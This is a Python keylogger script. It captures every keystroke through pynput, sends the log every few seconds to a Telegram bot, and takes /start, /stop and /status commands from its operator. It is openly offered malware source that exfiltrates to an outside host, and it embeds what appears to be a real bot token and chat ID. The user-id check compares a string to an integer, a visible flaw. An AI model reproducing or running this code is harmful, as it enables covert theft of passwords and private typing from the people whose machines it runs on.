import pynput.keyboard
from pynput.keyboard import Key, Listener
import threading
import requests
import time

class TelegramKeylogger:
    def __init__(self, time_interval, bot_token, chat_id, user_id):
        self.log = "Keylogger started\n"
        self.interval = time_interval
        self.bot_token = bot_token
        self.chat_id = chat_id
        self.user_id = user_id
        self.active = True
        self.lock = threading.Lock()
        self.last_update_id = 0
        self.timer = None

        # Windows numpad virtual-key map (96-105)
        self.numpad_map = {
            96: "0", 97: "1", 98: "2", 99: "3", 100: "4",
            101: "5", 102: "6", 103: "7", 104: "8", 105: "9",
            110: ".", 107: "+", 109: "-", 106: "*", 111: "/"
        }

    def append_to_log(self, string):
        if self.active:
            with self.lock:
                self.log += string

    def process_key_press(self, key):
        if not self.active:
            return

        current_key = None

        # 1. Numpad first (key.char is None on Windows)
        if hasattr(key, "vk") and key.vk in self.numpad_map:
            current_key = self.numpad_map[key.vk]
        else:
            try:
                current_key = str(key.char) if key.char is not None else None
            except AttributeError:
                current_key = None

        if current_key is None:
            # special keys
            if key == Key.space:
                current_key = " "
            elif key == Key.backspace:
                current_key = "⌫"
            elif key == Key.enter:
                current_key = "\n"
            elif key == Key.tab:
                current_key = "\t"
            elif key in (Key.ctrl, Key.ctrl_l, Key.ctrl_r):
                current_key = "^"
            elif key in (Key.alt, Key.alt_l, Key.alt_r):
                current_key = "[ALT]"
            elif key in (Key.shift, Key.shift_l, Key.shift_r):
                current_key = "[SHIFT]"
            elif key == Key.esc:
                current_key = "[ESC]"
            else:
                current_key = f" [{str(key)}] "

        self.append_to_log(current_key)

    def send_to_telegram(self, text=None):
        payload_text = text if text is not None else self.log
        url = f"https://api.telegram.org/bot{self.bot_token}/sendMessage"
        payload = {
            "chat_id": self.chat_id,
            "text": payload_text[:4000]
            # NO parse_mode
        }
        try:
            r = requests.post(url, data=payload, timeout=15)
            if r.status_code == 200:
                print("Log sent successfully")
            else:
                print(f"Failed to send log: {r.text}")
        except Exception as e:
            print(f"Error sending to Telegram: {e}")

    def check_commands(self):
        url = f"https://api.telegram.org/bot{self.bot_token}/getUpdates"
        params = {"offset": self.last_update_id + 1, "timeout": 0}  # short poll
        try:
            r = requests.get(url, params=params, timeout=15)  # longer connect timeout
            if r.status_code != 200:
                return
            data = r.json()
            if not data.get("ok"):
                return
            for update in data.get("result", []):
                self.last_update_id = max(self.last_update_id, update["update_id"])
                msg = update.get("message")
                if not msg:
                    continue
                if msg.get("from", {}).get("id") != self.user_id:
                    continue
                text = msg.get("text", "").lower().strip()
                if text == "/stop":
                    self.active = False
                    self.send_to_telegram("Keylogger stopped")
                elif text == "/start":
                    self.active = True
                    self.send_to_telegram("Keylogger started")
                elif text == "/status":
                    status = "active" if self.active else "inactive"
                    self.send_to_telegram(f"Keylogger is {status}")
                elif text == "/help":
                    self.send_to_telegram("Commands: /start /stop /status /help")
        except Exception as e:
            print(f"Error checking commands: {e}")

    def report(self):
        if self.active:
            with self.lock:
                if self.log.strip():
                    self.send_to_telegram()
                    self.log = ""
            self.check_commands()
            self.timer = threading.Timer(self.interval, self.report)
            self.timer.daemon = True
            self.timer.start()

    def start(self):
        self.send_to_telegram("Keylogger is now active. Use /help for commands.")
        listener = Listener(on_press=self.process_key_press)
        with listener:
            self.report()
            listener.join()


# ========== PUT YOUR REAL VALUES HERE ==========
BOT_TOKEN = "8848766895:AAHxrjSBn3-J8Ep6XWwHFGbuHPiWoGZJZxU"
CHAT_ID   = "1977344079"
USER_ID   = "1977344079"          # integer, not string
# ==============================================

keylogger = TelegramKeylogger(5, BOT_TOKEN, CHAT_ID, USER_ID)
keylogger.start()